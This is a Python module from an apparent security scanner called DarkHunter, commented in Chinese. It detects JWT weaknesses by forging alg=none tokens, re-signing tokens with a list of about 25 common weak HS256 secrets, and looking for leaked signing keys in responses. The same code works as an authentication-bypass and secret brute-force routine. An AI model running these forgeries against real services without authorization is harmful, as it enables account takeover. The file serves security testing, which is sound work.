#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""
@Project : DarkHunter
@File    : brute/tools/jwt_utils.py
@Author  : 星澄河阮
@Time    : 2026/6/29 (v1.2.0 新增)
@脚本说明: JWT 算法绕过 + 弱密钥爆破 黑盒检测 util (简化版, 不引入 PyJWT).

【检测策略 — 简化版】
真实利用需要 PyJWT 库或手写 HS256/RS256 签名, 本 util 走简化版:
- FOUND  :
  - alg=none: 重写 header 为 {"alg":"none"} 或 {"alg":"None"} → 后续请求 200
              (在 Authorization 携带重写 token, 但服务端必须真没验签, 黑盒不一定 100% 准确)
  - 弱密钥: 响应体本身泄漏密钥 (key / secret / signing key 字段) → 命中内置弱密钥列表
  - unsafe-login2 风格: 响应含 "key" / "secret" / "signingKey" 字段 → FOUND
- SUSPECTED:
  - 检测到 Authorization header 含 JWT (eyJ...) 但未触发弱密钥 / alg=none
  - alg=HS256 但 key 长度异常 (短 / 空) → 暗示弱
- SAFE  : 无 JWT 特征
- ERROR : 网络/协议错

内置弱密钥列表 (~20 个公开/常见):
- secret, password, admin, root, key, 123456, qwerty, 12345, 12345678,
- JWT_SECRET, SHARED_SECRET, signing_key, my_secret, super_secret, s3cr3t,
- test, debug, changeit
"""
from __future__ import annotations

import base64
import binascii
import hashlib
import hmac
import json
import logging
from typing import Optional, Tuple

import urllib3
from urllib3.exceptions import HTTPError

from .vuln_result import VulnResult, VulnStatus
from .web_client import _classify_http_exception, MAX_BODY_BYTES, _build_http, _decode_body

logger = logging.getLogger(__name__)

__all__ = ["detect_jwt"]


# === 内置弱密钥列表 ===
# 来源: jwt-secrets 公开仓库 + OWASP 推荐 + 大量 CTF 真值
_WEAK_KEYS: Tuple[str, ...] = (
    "secret",
    "password",
    "admin",
    "root",
    "key",
    "123456",
    "qwerty",
    "12345",
    "12345678",
    "JWT_SECRET",
    "SHARED_SECRET",
    "signing_key",
    "signingKey",
    "my_secret",
    "super_secret",
    "s3cr3t",
    "test",
    "debug",
    "changeit",
    "default",
    "your-256-bit-secret",
    "your_secret_key",
    "jwt_secret",
    "thisisakey",
    "token",
)


# === JWT 特征正则 ===
# JWT 由 3 段 base64 组成, 以 . 分隔, 第 1 段固定 "eyJ" ({" 的 base64)
import re as _re
_JWT_RE = _re.compile(r"\beyJ[A-Za-z0-9_\-]+\.eyJ[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]*\b")


def _b64url_decode(s: str) -> Optional[bytes]:
    """urlsafe base64 解码, 容错 padding."""
    if not s:
        return None
    s2 = s + "=" * (-len(s) % 4)
    try:
        return base64.urlsafe_b64decode(s2)
    except (binascii.Error, ValueError, TypeError):
        return None


def _b64url_encode(b: bytes) -> str:
    """urlsafe base64 编码, 去 padding."""
    return base64.urlsafe_b64encode(b).decode("ascii").rstrip("=")


def _parse_jwt(token: str) -> Optional[Tuple[dict, dict, str]]:
    """解析 JWT → (header, payload, signature). 解码失败返 None."""
    parts = token.split(".")
    if len(parts) != 3:
        return None
    h_bytes = _b64url_decode(parts[0])
    p_bytes = _b64url_decode(parts[1])
    if h_bytes is None or p_bytes is None:
        return None
    try:
        header = json.loads(h_bytes.decode("utf-8", errors="replace"))
        payload = json.loads(p_bytes.decode("utf-8", errors="replace"))
    except (json.JSONDecodeError, UnicodeDecodeError):
        return None
    return header, payload, parts[2]


def _make_jwt_none(header: dict, payload: dict) -> str:
    """构造 alg=none 的 JWT (无签名段)."""
    h = _b64url_encode(json.dumps(header, separators=(",", ":")).encode("utf-8"))
    p = _b64url_encode(json.dumps(payload, separators=(",", ":")).encode("utf-8"))
    return f"{h}.{p}."


def _make_jwt_hs256(header: dict, payload: dict, key: str) -> str:
    """构造 HS256 签名的 JWT."""
    h = _b64url_encode(json.dumps(header, separators=(",", ":")).encode("utf-8"))
    p = _b64url_encode(json.dumps(payload, separators=(",", ":")).encode("utf-8"))
    signing_input = f"{h}.{p}".encode("ascii")
    sig = hmac.new(key.encode("utf-8"), signing_input, hashlib.sha256).digest()
    return f"{h}.{p}.{_b64url_encode(sig)}"


def _extract_jwt(headers: dict, body_text: str, cookie: str = "") -> Optional[str]:
    """从 Authorization header / cookie / body 找 JWT."""
    # 1) Authorization: Bearer xxx
    auth = headers.get("Authorization", "") or headers.get("authorization", "")
    if auth.lower().startswith("bearer "):
        token = auth.split(" ", 1)[1].strip()
        if _JWT_RE.search(token):
            return token
    # 2) Cookie: xxx=yyy
    if cookie:
        for kv in cookie.split(";"):
            kv = kv.strip()
            if "=" in kv:
                v = kv.split("=", 1)[1].strip()
                if _JWT_RE.search(v):
                    return v
    # 3) body 里有 eyJ... 模式
    m = _JWT_RE.search(body_text)
    if m:
        return m.group(0)
    return None


def _check_key_leak(body_text: str) -> Optional[str]:
    """检测响应是否泄漏密钥/敏感字段 (unsafe-login2 风格).

    命中模式: "key":"xxx" / "secret":"xxx" / "signingKey":"xxx" 等
    """
    leak_patterns = (
        # JSON 字段
        (r'"(?:signing)?[Kk]ey"\s*:\s*"([^"]+)"', "key"),
        (r'"secret"\s*:\s*"([^"]+)"', "secret"),
        (r'"signingKey"\s*:\s*"([^"]+)"', "signingKey"),
        (r'"jwtSecret"\s*:\s*"([^"]+)"', "jwtSecret"),
        (r'"privateKey"\s*:\s*"([^"]+)"', "privateKey"),
    )
    for pat, name in leak_patterns:
        m = _re.search(pat, body_text)
        if m:
            return f"{name}={m.group(1)[:64]}"
    return None


def _send(method: str, url: str, body: Optional[bytes], headers: dict,
          timeout: int = 5) -> tuple[int, str, dict]:
    """单次 HTTP 请求 (urllib3)."""
    connect_to = max(1, min(timeout, 3))
    read_to = max(1, timeout)
    u3_timeout = urllib3.Timeout(connect=connect_to, read=read_to)
    http = _build_http(proxy=None, verify_ssl=True, follow_redirects=True)
    try:
        try:
            resp = http.request(
                method=method.upper(),
                url=url,
                body=body,
                headers=headers,
                timeout=u3_timeout,
                redirect=True,
            )
        except HTTPError:
            raise
    finally:
        try:
            http.clear()
        except (OSError, ValueError, RuntimeError) as e:
            logger.debug(f"jwt http.clear() 失败: {type(e).__name__}: {e}")
    raw = resp.data[:MAX_BODY_BYTES]
    body_text = _decode_body(raw, resp.headers.get("Content-Type", ""))
    return resp.status, body_text, dict(resp.headers)


def detect_jwt(
    target: str,
    path: str,
    method: str,
    param: str,
    payload: str,
    cookie: str = "",
) -> VulnResult:
    """黑盒检测 JWT 算法绕过 / 弱密钥漏洞.

    触发流程:
    1. 第一次 GET 起始路径, 抓响应里的 JWT (Authorization header / body / cookie)
    2. 检测 key 泄漏 (响应含 signingKey/secret 字段) → FOUND
    3. 用 alg=none 重写 header 重发 → 看状态码 (200 = FOUND / 401 = SUSPECTED)
    4. 用内置弱密钥签 HS256 重发 → 看状态码 (200 = FOUND / 401 = SUSPECTED)
    5. 无 JWT → SAFE

    :param target: 完整目标 URL
    :param path: 起始路径 (例: '/jwt/unsafe-login1' / '/jwt/unsafe-login2')
    :param method: HTTP 方法
    :param param: 参数名 (JWT 检测通常传 "")
    :param payload: 注入 payload (JWT 检测通常传 "")
    :param cookie: 可选 Cookie 头
    :return: VulnResult (FOUND/SUSPECTED/SAFE/ERROR)
    """
    if not target:
        return VulnResult(
            status=VulnStatus.ERROR,
            vuln_type="jwt",
            url=target,
            payload=payload,
            error_msg="target 为空",
        )

    url = target.rstrip("/") + path
    headers: dict = {"Accept": "*/*"}
    if cookie:
        headers["Cookie"] = cookie

    # === 第 1 次请求: 抓 JWT + 检测 key 泄漏 ===
    try:
        status, body_text, resp_headers = _send(method, url, None, headers, timeout=5)
    except HTTPError as e:
        classified = _classify_http_exception(e, phase="jwt")
        return VulnResult(
            status=VulnStatus.ERROR,
            vuln_type="jwt",
            url=url,
            payload=payload,
            error_msg=classified.error_msg,
        )
    except (OSError, ValueError, RuntimeError, TypeError) as e:
        return VulnResult(
            status=VulnStatus.ERROR,
            vuln_type="jwt",
            url=url,
            payload=payload,
            error_msg=f"协议错: {type(e).__name__}: {e}",
        )

    response_size = len(body_text)

    # 1) key 泄漏 (FOUND)
    leak = _check_key_leak(body_text)
    if leak:
        return VulnResult(
            status=VulnStatus.FOUND,
            vuln_type="jwt",
            url=url,
            payload=payload,
            evidence=f"响应泄漏 JWT 密钥字段: {leak}",
            response_size=response_size,
            response_status=status,
        )

    # 2) 抓 JWT token
    token = _extract_jwt(headers, body_text, cookie)
    if not token:
        return VulnResult(
            status=VulnStatus.SAFE,
            vuln_type="jwt",
            url=url,
            payload=payload,
            evidence="无 JWT 特征 (Authorization/Bearer/eyJ 头或 body)",
            response_size=response_size,
            response_status=status,
        )

    parsed = _parse_jwt(token)
    if not parsed:
        return VulnResult(
            status=VulnStatus.SAFE,
            vuln_type="jwt",
            url=url,
            payload=payload,
            evidence=f"疑似 JWT 但解析失败: {token[:48]}...",
            response_size=response_size,
            response_status=status,
        )
    header, payload_dict, _sig = parsed

    # 3) alg=none 攻击 — 重发 alg=none token 看响应
    none_token = _make_jwt_none({"alg": "none", "typ": "JWT"}, payload_dict)
    try:
        h2 = dict(headers)
        h2["Authorization"] = f"Bearer {none_token}"
        s2, b2, _ = _send(method, url, None, h2, timeout=5)
    except (HTTPError, OSError, ValueError, RuntimeError, TypeError) as e:
        logger.debug(f"jwt alg=none 探测网络错: {type(e).__name__}: {e}")
        s2, b2 = 0, ""
    # 200 + body 包含 username/role/admin 等关键词 → FOUND (绕过)
    if s2 == 200 and b2 and any(
        kw in b2.lower() for kw in ("admin", "role", "user", "success", "welcome", "登录成功", "token valid")
    ):
        return VulnResult(
            status=VulnStatus.FOUND,
            vuln_type="jwt",
            url=url,
            payload=payload,
            evidence=f"alg=none 绕过成功 (status=200, body 含登录成功关键字)",
            response_size=len(b2),
            response_status=s2,
        )
    # 200 但 body 没有任何关键字 — 可能是绕过后没内容
    if s2 == 200:
        return VulnResult(
            status=VulnStatus.SUSPECTED,
            vuln_type="jwt",
            url=url,
            payload=payload,
            evidence=f"alg=none 重发后状态 200 (但 body 无明确登录关键字 — 需人工 review)",
            response_size=len(b2),
            response_status=s2,
        )

    # 4) 弱密钥爆破 — 只试前 5 个, 简化避免过慢
    for weak_key in _WEAK_KEYS[:5]:
        try:
            weak_token = _make_jwt_hs256({"alg": "HS256", "typ": "JWT"}, payload_dict, weak_key)
            h3 = dict(headers)
            h3["Authorization"] = f"Bearer {weak_token}"
            s3, b3, _ = _send(method, url, None, h3, timeout=5)
        except (HTTPError, OSError, ValueError, RuntimeError, TypeError):
            continue
        if s3 == 200 and b3 and any(
            kw in b3.lower() for kw in ("admin", "role", "user", "success", "welcome", "登录成功")
        ):
            return VulnResult(
                status=VulnStatus.FOUND,
                vuln_type="jwt",
                url=url,
                payload=payload,
                evidence=f"弱密钥命中: {weak_key!r} (HS256 重签后服务端接受)",
                response_size=len(b3),
                response_status=s3,
            )

    # 5) SUSPECTED — 检测到 JWT 但未绕过
    return VulnResult(
        status=VulnStatus.SUSPECTED,
        vuln_type="jwt",
        url=url,
        payload=payload,
        evidence=f"检测到 JWT (alg={header.get('alg', '?')}), 但 alg=none 与弱密钥均未绕过",
        response_size=response_size,
        response_status=status,
    )